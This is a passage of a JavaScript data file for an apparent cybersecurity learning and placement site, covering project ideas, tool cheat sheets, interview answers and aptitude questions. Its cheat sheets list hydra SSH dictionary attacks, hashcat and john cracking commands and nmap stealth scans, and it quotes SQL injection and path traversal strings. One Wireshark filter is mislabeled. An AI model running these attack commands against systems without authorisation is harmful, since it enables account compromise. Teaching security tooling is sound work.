                "Implement defense 1: Sanitize using Context-Aware HTML Entity Encoding (`&` → `&amp;`, `<` → `&lt;`, `>` → `&gt;`).",
                "Implement defense 2: Configure Content Security Policy header: `Content-Security-Policy: default-src 'self'; script-src 'self'`.",
                "Implement defense 3: Set `HttpOnly` flag on sensitive authentication session cookies."
            ],
            keyTakeaway: "`HttpOnly` cookies cannot be accessed by client-side JavaScript via `document.cookie`, neutralizing XSS session hijacking attacks."
        }
    ],

    // 5 Real-world Projects (specifically selected for 2nd Year Portfolio)
    projects: [
        {
            id: "p1",
            title: "Vulnerability Scanner (Web App)",
            tech: "Python, Requests, BeautifulSoup, SQLite",
            difficulty: "Intermediate",
            badge: "Top Rated",
            description: "Build an automated security crawler that audits websites for common misconfigurations and vulnerabilities.",
            features: [
                "Crawls target domain URLs recursively up to configurable depth.",
                "Detects Missing Security Headers: X-Frame-Options, Content-Security-Policy, Strict-Transport-Security (HSTS), X-Content-Type-Options.",
                "Tests form inputs for basic SQL injection payloads (`' OR 1=1--`) and reflects errors.",
                "Scans for sensitive exposed directories (`/.git/`, `/admin/`, `/.env`, `/phpinfo.php`).",
                "Generates an HTML executive vulnerability report with CVSS severity badges."
            ],
            githubTemplate: "https://github.com/topics/vulnerability-scanner-python"
        },
        {
            id: "p2",
            title: "Network Packet Analyzer",
            tech: "Python, Scapy, Matplotlib, Tkinter",
            difficulty: "Intermediate",
            badge: "Networking Core",
            description: "A desktop network sniffer capable of capturing, decoding, and charting live Ethernet and TCP/IP packets in real-time.",
            features: [
                "Raw packet sniffing using Python's `scapy.all.sniff()` function.",
                "Extracts source/destination IP, MAC addresses, TCP flags (SYN, ACK, FIN, RST), and payload sizes.",
                "Detects potential Port Scan activity (SYN Flood detection algorithm).",
                "Visualizes bandwidth usage and protocol breakdown (HTTP, DNS, TLS, ARP) using Matplotlib charts.",
                "Exports captured packets to `.pcap` files compatible with Wireshark."
            ],
            githubTemplate: "https://github.com/topics/packet-sniffer"
        },
        {
            id: "p3",
            title: "Secure Web Application with Auth",
            tech: "Node.js / Express, bcrypt, JWT, Helmet.js",
            difficulty: "Intermediate",
            badge: "Fullstack + Security",
            description: "A production-grade authenticated student portal with defense-in-depth security controls implemented at every layer.",
            features: [
                "Password storage using `bcrypt` with salt rounds = 12 (protection against rainbow tables).",
                "JWT authentication stored in `HttpOnly`, `Secure`, `SameSite=Strict` cookies.",
                "Rate limiting with `express-rate-limit` to prevent brute force login attacks (max 5 attempts per 15 mins).",
                "Protection against HTTP Header attacks using `helmet` middleware.",
                "SQL injection prevention using parameterized queries with PostgreSQL/Sequelize."
            ],
            githubTemplate: "https://github.com/topics/secure-authentication"
        },
        {
            id: "p4",
            title: "Log Analysis & SIEM Dashboard",
            tech: "Python, Flask, Chart.js, GeoIP2",
            difficulty: "Advanced",
            badge: "SOC Ready",
            description: "A lightweight Security Operations Center dashboard that parses web server logs and plots real-time threat intelligence.",
            features: [
                "Parses Apache/Nginx `access.log` using regular expressions.",
                "Flags suspicious HTTP response codes (401 Unauthorized spikes, 403 Forbidden, 404 scanning).",
                "GeoIP lookup mapping attacker IP addresses to countries using MaxMind GeoLite2 database.",
                "Generates alerts for Directory Traversal attempts (`../../etc/passwd`) and SQL injection strings.",
                "Interactive Chart.js dashboard displaying Top 10 Attacking IPs and Attack Timeline."
            ],
            githubTemplate: "https://github.com/topics/log-analyzer"
        },
        {
            id: "p5",
            title: "CTF Write-ups & Research Portfolio",
            tech: "Markdown, GitHub Pages, OverTheWire, PicoCTF",
            difficulty: "Beginner - Intermediate",
            badge: "Career Showcase",
            description: "A public technical documentation site publishing structured write-ups for 15+ CTF challenges with remediation guidance.",
            features: [
                "Follows professional vulnerability documentation format: Summary, Severity (CVSS), Proof-of-Concept, Impact, Remediation.",
                "Covers Web Exploitation, Cryptography, Forensics, and Linux Privilege Escalation.",
                "Hosted for free on GitHub Pages using MkDocs or Hugo.",
                "Serves as the #1 portfolio proof of practical skills when interviewing for SOC L1 or PenTest roles."
            ],
            githubTemplate: "https://github.com/topics/ctf-writeups"
        }
    ],

    // Quick Tools
    tools: [
        {
            id: "kali",
            name: "Kali Linux Guide",
            desc: "Command cheat sheet & utility references",
            commands: [
                { cmd: "sudo nmap -sS -sV -O <IP>", desc: "Stealth SYN scan with service & OS detection" },
                { cmd: "gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt", desc: "Discover hidden web directories" },
                { cmd: "hydra -l admin -P /usr/share/wordlists/rockyou.txt <IP> ssh", desc: "Dictionary password attack on SSH service" },
                { cmd: "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt", desc: "Crack password hashes using John the Ripper" },
                { cmd: "tcpdump -i eth0 -n \"tcp port 80\"", desc: "Capture real-time HTTP packets from terminal" },
                { cmd: "chmod 755 <file> && chown root:root <file>", desc: "Set standard executable permissions & owner" }
            ]
        },
        {
            id: "wireshark",
            name: "Wireshark Filter Helper",
            desc: "Search & generate packet capture display filters",
            filters: [
                { name: "All HTTP POST requests", filter: "http.request.method == \"POST\"" },
                { name: "Detect cleartext HTTP basic auth", filter: "http.authorization" },
                { name: "Filter specific IP communication", filter: "ip.addr == 192.168.1.1" },
                { name: "TCP SYN packets (Port Scan detection)", filter: "tcp.flags.syn == 1 && tcp.flags.ack == 0" },
                { name: "DNS queries for malicious domains", filter: "dns.flags.response == 0" },
                { name: "Detect TCP Retransmissions / packet drops", filter: "tcp.analysis.retransmission" }
            ]
        },
        {
            id: "burp",
            name: "Burp Suite Cheat Sheet",
            desc: "Web penetration testing proxy setup & tricks",
            features: [
                { item: "Proxy Intercept", tip: "Configure browser proxy to 127.0.0.1:8080. Install Burp CA certificate in browser authorities." },
                { item: "Repeater (Ctrl+R)", tip: "Send any intercepted request to Repeater to modify headers, SQL payloads, and cookies repeatedly." },
                { item: "Intruder (Ctrl+I)", tip: "Automate payload injections: Sniper (single parameter), Pitchfork (parallel lists), Cluster Bomb." },
                { item: "Decoder (Ctrl+D)", tip: "Instantly encode/decode Base64, URL encoding, Hex, HTML entities, and compute MD5/SHA256." }
            ]
        },
        {
            id: "hashcat",
            name: "Hashcat & Password Auditing",
            desc: "GPU accelerated password recovery modes",
            features: [
                { item: "MD5 Hash Cracking", tip: "hashcat -m 0 -a 0 hashes.txt rockyou.txt" },
                { item: "SHA-256 Hash Cracking", tip: "hashcat -m 1400 -a 0 hashes.txt rockyou.txt" },
                { item: "NTLM (Windows Passwords)", tip: "hashcat -m 1000 -a 0 ntlm_hashes.txt rockyou.txt" },
                { item: "Bcrypt Hash Auditing", tip: "hashcat -m 3200 -a 0 bcrypt_hashes.txt rockyou.txt" }
            ]
        },
        {
            id: "compiler",
            name: "Online Security Compiler & Sandbox",
            desc: "Test Python security scripts, hash generators, and encoding tools directly in-browser."
        }
    ],

    // Career & Placement Preparation
    careerPrep: {
        targetCompanies: [
            { name: "TCS Cyber Defense Practice", roles: "Cyber Security Analyst, Threat Hunter", package: "₹4.5 - 7.5 LPA", process: "NQT Aptitude + Technical (Networking, Linux, OWASP) + HR" },
            { name: "Infosys Cyber Next", roles: "Associate Security Analyst, SOC L1", package: "₹4.2 - 6.8 LPA", process: "Online Assessment + Core Security Interview + Behavioral" },
            { name: "Zoho Security Team", roles: "Application Security Engineer, Security QA", package: "₹6.0 - 10.0 LPA", process: "Programming Round (C/Java) + Advanced System Security + Technical Interview" },
            { name: "Wipro CyberTransform", roles: "Vulnerability Management Analyst", package: "₹4.0 - 6.5 LPA", process: "Elite National Talent Hunt + Security Technical Round" },
            { name: "Big 4 (EY, PwC, Deloitte, KPMG)", roles: "Cyber Risk Consultant, IT Auditor", package: "₹6.5 - 11.0 LPA", process: "Case Study + Cyber Frameworks (ISO 27001/NIST) + Partner Interview" }
        ],
        interviewQuestions: [
            {
                q: "What is the difference between Symmetric and Asymmetric Encryption?",
                a: "Symmetric encryption uses a single shared secret key for both encryption and decryption (e.g., AES, DES). It is very fast and efficient for bulk data. Asymmetric encryption uses a mathematically linked key pair: a Public key for encryption and a Private key for decryption (e.g., RSA, ECC). It solves the key distribution problem but is computationally heavier. In modern protocols like HTTPS/TLS, asymmetric encryption is used during the handshake to securely exchange a symmetric session key, which is then used for fast data encryption."
            },
            {
                q: "Explain the TCP 3-Way Handshake and what happens during a SYN Flood attack.",
                a: "The TCP 3-way handshake establishes a reliable connection: Client sends SYN (Synchronize), Server responds with SYN-ACK (Synchronize-Acknowledge), Client sends ACK (Acknowledge), and connection is ESTABLISHED. In a SYN Flood DDoS attack, an attacker sends an overwhelming barrage of SYN packets from spoofed IPs without sending the final ACK. The server allocates memory in its SYN backlog queue waiting for ACKs until system resources are exhausted, causing legitimate connection attempts to be refused. Mitigation: SYN Cookies, reducing SYN-RECEIVED timer, firewall rate limiting."
            },
            {
                q: "What is SQL Injection and how do you prevent it?",
                a: "SQL Injection occurs when untrusted user input is directly concatenated into a dynamic SQL query string, allowing an attacker to manipulate the query structure (e.g., `' OR '1'='1' --`). This allows unauthorized reading of sensitive databases, authentication bypass, data modification, or administrative command execution. Prevention: Always use Parameterized Queries (Prepared Statements) with libraries like PDO, Hibernate, or ORMs, which treat user input strictly as literal values rather than executable code. Also enforce the Principle of Least Privilege on database user accounts."
            },
            {
                q: "What is the Difference Between an IDS and an IPS?",
                a: "An IDS (Intrusion Detection System) is a passive, out-of-band monitoring device that inspects copied network traffic, detects suspicious patterns using signatures or anomalies, and generates alerts for security analysts. It does NOT stop the traffic. An IPS (Intrusion Prevention System) is placed inline with network traffic; upon detecting malicious packets, it actively drops the packets or resets the TCP connection immediately in real time before damage occurs."
            },
            {
                q: "What are the common Linux file permission numbers and what is SUID?",
                a: "Linux permissions use octal notation: Read = 4, Write = 2, Execute = 1. A permission of `755` grants Owner Read/Write/Execute (4+2+1=7), Group Read/Execute (4+0+1=5), and Others Read/Execute (4+0+1=5). `644` means Owner Read/Write (6), Group Read (4), Others Read (4). SUID (Set Owner User ID, octal 4000) is a special permission bit on an executable file that allows anyone executing the file to temporarily run it with the permissions of the file owner (typically root, like `/usr/bin/passwd`). If misconfigured, SUID binaries allow standard users to escalate privileges to root."
            }
        ]
    },

    // Aptitude Practice & Placement Drills
    aptitude: {
        totalQuestions: "3,000+",
        tracks: [
            {
                id: "quant",
                title: "Quantitative Aptitude",
                icon: "fa-calculator",
                color: "cyan",
                badge: "1,200+ Questions",
                desc: "Modular arithmetic, prime numbers, probability, percentages, time & work, ratio & averages.",
                topics: ["Modular Arithmetic for RSA", "Prime Numbers & Factors", "Probability & Hash Collisions", "Time, Speed & Work", "Percentages & Profit/Loss", "Subnet Mask Calculations"]
            },
            {
                id: "logical",
                title: "Logical Reasoning",
                icon: "fa-brain",
                color: "purple",
                badge: "950+ Questions",
                desc: "Boolean logic, truth tables, cipher coding-decoding, syllogisms, series completion, blood relations.",
                topics: ["Boolean Logic Gates", "Cipher Coding-Decoding", "Number & Letter Series", "Syllogisms & Deductions", "Seating & Directions", "Data Sufficiency"]
            },
            {
                id: "verbal",
                title: "Verbal Ability",
                icon: "fa-spell-check",
                color: "green",
                badge: "650+ Questions",
                desc: "Sentence correction, technical reading comprehension, error spotting, vocabulary & para jumbles.",
                topics: ["Sentence Correction & Grammar", "Security Policy Comprehension", "Synonyms & Antonyms", "Spotting Errors in Text", "Para Jumbles", "Cloze Test"]
            },
            {
                id: "company",
                title: "Company Placement Packs",
                icon: "fa-building-columns",
                color: "amber",
                badge: "Top 4 Companies",
                desc: "Targeted aptitude question patterns for TCS NQT, Infosys, Zoho, and Cognizant.",
                topics: ["TCS NQT Foundation & Advanced", "Infosys Mathematical & Reasoning", "Zoho General Aptitude & C-Logic", "Cognizant GenC Quantitative"]
            }
        ],
        sampleQuestions: [
            {
                id: "aq1",
                category: "Quantitative (Cryptographic Math)",
                company: "TCS NQT / Zoho",
                q: "In RSA Cryptography, two prime numbers p = 7 and q = 11 are selected. What is Euler's totient function φ(n)?",
                options: ["A) 77", "B) 60", "C) 70", "D) 18"],
                correct: 1, // index 1 is "B) 60"
                explanation: "For n = p × q where p and q are prime numbers, Euler's totient function is φ(n) = (p - 1) × (q - 1). Therefore, φ(77) = (7 - 1) × (11 - 1) = 6 × 10 = 60."
            },
            {
                id: "aq2",
                category: "Quantitative (Modular Arithmetic)",
                company: "Infosys / TCS",
                q: "What is the remainder when (17^100) is divided by 5? [Find (17^100) mod 5]",
                options: ["A) 1", "B) 2", "C) 3", "D) 4"],
                correct: 0, // A) 1
                explanation: "17 ≡ 2 (mod 5). By Fermat's Little Theorem, for prime p=5, 2^(5-1) = 2^4 ≡ 1 (mod 5). Since 100 is a multiple of 4, (2^4)^25 ≡ 1^25 ≡ 1 (mod 5). The remainder is 1."
            },
            {
                id: "aq3",
                category: "Logical Reasoning (Cipher Logic)",
                company: "Zoho / Cognizant",
                q: "If in a Caesar cipher 'FIREWALL' is encoded as 'HKTGYCNN', how will 'DEFENDER' be encoded using the same logic?",
                options: ["A) FGHGPFGT", "B) FGHGPHGT", "C) FGHPGGHT", "D) FHGGPGHT"],
                correct: 0, // A) FGHGPFGT
                explanation: "Each letter is shifted forward by +2 positions in alphabetical order: D(+2)→F, E(+2)→G, F(+2)→H, E(+2)→G, N(+2)→P, D(+2)→F, E(+2)→G, R(+2)→T. Result: FGHGPFGT."
            },
            {
                id: "aq4",
                category: "Quantitative (Networking Subnetting)",
                company: "Cisco / TCS Cyber Defense",
                q: "A network router assigns a CIDR block with subnet mask /28 (255.255.255.240). How many usable host IP addresses are available for workstations in this subnet?",
                options: ["A) 16", "B) 14", "C) 30", "D) 32"],
                correct: 1, // B) 14
                explanation: "Total bits = 32. Host bits = 32 - 28 = 4 bits. Total IP addresses = 2^4 = 16. Subtracting 2 reserved addresses (1 for Network ID, 1 for Broadcast ID), usable host IPs = 16 - 2 = 14."
            },
            {
                id: "aq5",
                category: "Quantitative (Time & Work)",
                company: "TCS / Infosys",
                q: "A senior security engineer can patch a critical server cluster in 6 hours, while a junior analyst takes 12 hours. How long will it take if both work simultaneously?",
                options: ["A) 3 hours", "B) 4 hours", "C) 4.5 hours", "D) 5 hours"],
                correct: 1, // B) 4 hours
                explanation: "Combined rate per hour = (1/6) + (1/12) = (2/12) + (1/12) = 3/12 = 1/4. Total time required = 1 / (1/4) = 4 hours."
            },
            {
                id: "aq6",
                category: "Quantitative (Probability)",
                company: "Cognizant / Wipro",
                q: "A network segment captures 8 packets: 5 are benign traffic and 3 are malicious port scans. If 2 packets are randomly inspected without replacement, what is the probability that both are malicious?",
                options: ["A) 3/28", "B) 9/64", "C) 1/8", "D) 3/14"],
                correct: 0, // A) 3/28
                explanation: "P(1st malicious) = 3/8. Since drawing is without replacement, P(2nd malicious) = 2/7. Joint probability = (3/8) × (2/7) = 6/56 = 3/28."
            }
        ]
    }
};

if (typeof window !== "undefined") {
    window.CYBER_DATA = CYBER_DATA;
}
